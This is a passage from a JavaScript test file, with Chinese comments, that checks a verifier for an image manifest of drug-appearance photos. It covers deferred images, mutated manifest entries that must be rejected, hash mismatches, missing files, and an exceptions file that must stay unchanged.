  fs.writeFileSync(path.join(imgDir, path.basename(file0)), content);
  fs.writeFileSync(path.join(imgDir, path.basename(file2)), content);
  const base = () => ({
    meta: { schema: 1, count: 2, source_rows: 2, vocab: { color: ['白'], shape: ['圓形'], score_mark: ['無'] } },
    items: [
      { id, imgs: [
        { file: file0, src: 'https://mcp.fda.gov.tw/a?c=o', sha256: sha, src_bytes: 99 },
        { file: file1, src: 'https://mcp.fda.gov.tw/b?c=o', sha256: null, src_bytes: null, deferred: true },
      ] },
      { id: id2, imgs: [{ file: file2, src: rows[1]['外觀圖檔連結'], sha256: sha, src_bytes: 99 }] },
    ],
  });
  const errsOf = (p) => verify(p, rows, { imgDir }).filter((e) => !e.startsWith('search.js 的'));

  // (a) 合法延後圖：檔案不存在 → 通過；殘留舊檔（內容與任何 sha 無關）→ 仍通過，不得拿去比
  assert.deepEqual(errsOf(base()), [], 'C29a: 合法延後圖（缺檔）被拒');
  fs.writeFileSync(path.join(imgDir, path.basename(file1)), Buffer.from('stale old photo'));
  assert.deepEqual(errsOf(base()), [], 'C29a: 殘留舊檔時合法延後圖被拒（不該比對延後圖的內容）');
  assert.equal(verify(base(), rows, { imgDir }).deferred, 1);

  // (b) 只改一處，各自必須被拒
  const muts = [
    ['file 命名空間錯誤', (p) => { p.items[0].imgs[1].file = `img/${assetKey(id2)}-1.webp`; }, /file 應為/],
    ['src 換成相鄰記錄的', (p) => { p.items[0].imgs[1].src = rows[1]['外觀圖檔連結']; }, /imgs 來源不符/],
    ['來源圖順序調換', (p) => { p.items[0].imgs.reverse(); }, /imgs 來源不符/],
    ['來源圖少一張', (p) => { p.items[0].imgs.pop(); }, /imgs 來源不符/],
    ['src_bytes 非 null', (p) => { p.items[0].imgs[1].src_bytes = 5; }, /src_bytes 必須是 null/],
    ['deferred:false', (p) => { p.items[0].imgs[1].deferred = false; }, /deferred 只允許 true/],
    ['deferred 配合法 sha256', (p) => { p.items[0].imgs[1].sha256 = sha; }, /sha256 必須是 null/],
    ['缺 deferred 卻 sha256 null', (p) => { delete p.items[0].imgs[1].deferred; }, /sha256 格式不合法/],
  ];
  for (const [label, mut, re] of muts) {
    const p = base();
    mut(p);
    const errs = errsOf(p);
    assert.ok(errs.some((e) => re.test(e)), `C29b: ${label} 未被拒（${errs.join(' / ') || '無錯誤'}）`);
  }

  // (c) 混合資料中，非延後圖的 hash 不符與缺檔照抓
  const badHash = base(); badHash.items[1].imgs[0].sha256 = 'b'.repeat(64);
  assert.ok(errsOf(badHash).some((e) => /檔案內容與 manifest 不符/.test(e)), 'C29c: 非延後圖 hash 不符被放過');
  fs.unlinkSync(path.join(imgDir, path.basename(file2)));
  assert.ok(errsOf(base()).some((e) => /檔案不存在/.test(e)), 'C29c: 非延後圖缺檔被放過');
});

test('C29f 延後流程不得寫入 image-exceptions.json（沿用 C13e）', () => {
  const ex = path.join(ROOT, 'data/image-exceptions.json');
  const before = fs.readFileSync(ex);
  const { ws } = stagedWithDeferred(3);
  assert.equal(run(['--out', ws.out, '--publish']).code, 0);
  assert.ok(before.equals(fs.readFileSync(ex)), 'C29f: 例外清單被改動');
});
